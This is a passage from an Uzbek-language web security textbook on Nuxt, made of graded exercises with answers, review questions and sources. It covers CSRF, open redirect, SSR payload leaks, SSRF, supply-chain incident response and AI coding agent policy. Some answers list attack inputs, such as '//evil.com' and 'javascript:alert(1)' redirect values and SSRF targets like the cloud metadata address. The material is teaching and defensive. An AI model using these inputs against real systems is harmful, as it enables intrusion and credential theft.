Kod — bobdagi `server/middleware/csrf.ts`, boshiga `if (event.path.startsWith('/api/webhooks/')) return` qo‘shiladi. Webhook’ni boshqa server (to‘lov tizimi) yuboradi — cookie va brauzer headerlari yo‘q, CSRF ma’nosiz. Uning himoyasi: provayder imzosini (HMAC header) tekshirish, timestamp bilan replay’ni bloklash, IP allowlist (bo‘lsa).
:::
::::

:::: ex qiyin | Open redirect
`safeRedirect` funksiyasi uchun 8 ta test holatini yozing (ruxsat etiladigan va rad etiladigan), jumladan `"/\\evil.com"`, `"//evil.com"`, `"javascript:alert(1)"`, `"/app?x=//evil.com"`.
::: ans
Ruxsat: `/app` → `/app`; `/app/tasks?status=todo` → o‘zi; `/app?x=//evil.com` → o‘zi (yo‘l o‘z saytimizda, query zararsiz). Rad (`fallback`): `//evil.com`, `/\\evil.com` (ba’zi brauzerlar `\` ni `/` deb tushunadi), `https://evil.com`, `javascript:alert(1)`, `undefined`/raqam/massiv. Vitest’da `it.each` bilan.
:::
::::

:::: ex o‘rta | Payload sizishi
`pages/profile/[id].vue` da `const { data } = await useFetch(`/api/users/${id}`)` — API to‘liq user yozuvini qaytaradi (`passwordHash`, `email`, `phone`, `role`). Sahifa faqat ism va avatarni ko‘rsatadi. Qanday muammo bor va uni ikki qatlamda tuzating.
::: ans
Butun obyekt SSR payload’iga (`__NUXT_DATA__`) yoziladi — sahifa kodini ko‘rgan har kim (va keshlangan bo‘lsa — boshqa foydalanuvchilar) maxfiy maydonlarni ko‘radi. 1) Server: ommaviy profil endpoint’i faqat `{ id, name, avatarUrl }` DTO qaytaradi. 2) Klient: `useFetch(..., { pick: ['name', 'avatarUrl'] })`. Asosiy tuzatish — serverda; `pick` qo‘shimcha.
:::
::::

:::: ex o‘rta | SSRF
“Havola oldindan ko‘rish” funksiyasi: server foydalanuvchi bergan URL’ni yuklab, `<title>` ni qaytaradi. Hujumchi qanday URL’lar bilan nimaga erisha oladi va himoya choralarini sanab bering.
::: ans
`http://169.254.169.254/latest/meta-data/` — bulut kalitlari; `http://localhost:6379` — ichki xizmatlar; `http://10.0.0.5/admin`; DNS rebinding; redirect orqali ichki manzilga. Himoya: faqat `https:`, ommaviy domenlar (yoki allowlist), DNS’ni resolve qilib ichki/loopback/link-local IP’larni rad etish, redirect’larni kuzatmaslik yoki har redirect’ni qayta tekshirish, timeout va javob hajmi cheklovi, alohida tarmoq segmentida ishlatish.
:::
::::

:::: ex qiyin | Supply chain hodisasi
Ertalab xabar: siz ishlatadigan `@acme/date-utils` paketining zararli versiyasi kecha 3 soat davomida npm’da bo‘lgan, `preinstall` orqali token’larni o‘g‘irlagan. Jamoangiz uchun birinchi 24 soatlik harakat rejasini yozing.
::: ans
1) Ta’sirni aniqlash: lockfile’lar, CI log’lari, dasturchilar `pnpm install` qilgan vaqt — zararli versiya o‘rnatilganmi? `minimumReleaseAge` va o‘chiq install skriptlar bo‘lsa, ehtimol himoyalangan. 2) Agar o‘rnatilgan bo‘lsa: o‘sha mashina va runner’lardagi barcha sirlarni almashtirish — npm, GitHub, bulut, SSH, `.env`, AI vosita konfiguratsiyasidagi kalitlar. 3) GitHub’da ruxsatsiz repo, workflow, deploy kalitlarini tekshirish. 4) Versiyani bloklash (`overrides`/`pnpm.overrides`), toza muhitda qayta build. 5) Advisory’dagi IOC’lar (domenlar) bo‘yicha tarmoq log’larini tekshirish. 6) Hodisa hisobotini yozish va jarayonni yangilash.
:::
::::

:::: ex o‘rta | AI agent siyosati
Jamoa AI coding agentidan keng foydalanadi. 6 banddan iborat xavfsizlik siyosatini yozing.
::: ans
1) Agent buyruq bajarish va paket o‘rnatishni faqat tasdiq bilan qiladi; ishonchsiz repo’da avtomatik rejim o‘chiq. 2) Har yangi bog‘liqlik qo‘lda tekshiriladi (mavjudligi, yoshi, maintainer, yuklashlar) — slopsquatting’ga qarshi. 3) Agent muhitida production sirlari yo‘q; kalitlar secret manager’da, minimal huquq bilan. 4) `.claude/`, `.vscode/`, `.github/`, MCP konfiguratsiyalari CODEOWNERS va code review ostida. 5) Agent yozgan kod oddiy kod kabi review qilinadi: avtorizatsiya, `v-html`, sirlar. 6) Supply chain hodisasida AI vosita kalitlari ham almashtiriladigan ro‘yxatga kiritilgan.
:::
::::

:::: ex qiyin | Avtorizatsiya testi
`PATCH /api/tasks/:id` endpoint’i uchun IDOR (boshqa tashkilot vazifasini o‘zgartirish) bo‘lmasligini tekshiradigan test stsenariylarini yozing.
::: ans
1) Login yo‘q → 401. 2) A tashkilot foydalanuvchisi B tashkilot vazifasini o‘zgartiradi → 404 (yoki 403; mavjudligini oshkor qilmaslik uchun 404 afzal). 3) A tashkilotidagi `viewer` roli → 403. 4) O‘z vazifasini o‘zgartirish → 200. 5) Body’da `projectId` yoki `organizationId` ni o‘zgartirishga urinish → e’tiborsiz qoldiriladi yoki 400 (mass assignment). 6) Eskirgan `version` → 409. Testlar — integratsion (`@nuxt/test-utils` yoki backend e2e), 10-bob.
:::
::::

:::: ex oson | Headerlarni tekshirish
Saytingizning javob headerlarini qanday tekshirasiz? Kamida uchta usulni ayting va qaysi headerlar bo‘lishi shartligini sanang.
::: ans
DevTools → Network → hujjat so‘rovi → Response Headers; `curl -I https://app.uz`; securityheaders.com yoki Mozilla Observatory; Playwright testida `response.headers()` ni tekshirish. Shart: CSP, HSTS, `X-Content-Type-Options: nosniff`, `Referrer-Policy`, `frame-ancestors`/`X-Frame-Options`, `Permissions-Policy`; shaxsiy sahifalarda `Cache-Control: private, no-store`.
:::
::::

::: q
1. XSS’ning uch turi qanday farq qiladi va har biriga misol keltiring.
2. CSP’dagi nonce va `strict-dynamic` qanday ishlaydi? Nega `'unsafe-inline'` xavfli?
3. Trusted Types qaysi muammoni hal qiladi?
4. SameSite cookie CSRF’ni qanday to‘xtatadi va qaysi holatlarda qo‘shimcha himoya kerak?
5. Nega token’ni `localStorage` da saqlash tavsiya etilmaydi? BFF bu muammoni qanday hal qiladi?
6. SSR qaysi yangi xavflarni olib keladi?
7. Supply chain hujumlariga qarshi eng arzon uchta chora qaysi?
8. AI coding agentlari qanday hujum yo‘liga aylanishi mumkin?
:::

::: src
- [OWASP Top 10:2025](https://owasp.org/Top10/2025/0x00_2025-Introduction/)
- [OWASP: Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [OWASP: CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [web.dev: Mitigate XSS with a strict CSP](https://web.dev/articles/strict-csp)
- [MDN: Trusted Types API](https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API)
- [web.dev: Baseline digest — February 2026](https://web.dev/blog/baseline-digest-feb-2026)
- [Mozilla Hacks: setHTML in Firefox 148 (2026-02)](https://hacks.mozilla.org/2026/02/goodbye-innerhtml-hello-sethtml-stronger-xss-protection-in-firefox-148/)
- [Web features explorer: Sanitizer API](https://web-platform-dx.github.io/web-features-explorer/features/sanitizer/)
- [DOMPurify](https://github.com/cure53/DOMPurify)
- [nuxt-security: Configuration](https://nuxt-security.vercel.app/getting-started/configuration)
- [React: Critical Security Vulnerability in React Server Components (2025-12-03)](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
- [Unit 42: Monitoring npm supply chain attacks (2026-07)](https://unit42.paloaltonetworks.com/monitoring-npm-supply-chain-attacks/)
- [Nuxt security advisories](https://github.com/nuxt/nuxt/security/advisories)
- [MDN: Using HTTP cookies](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Cookies)
:::
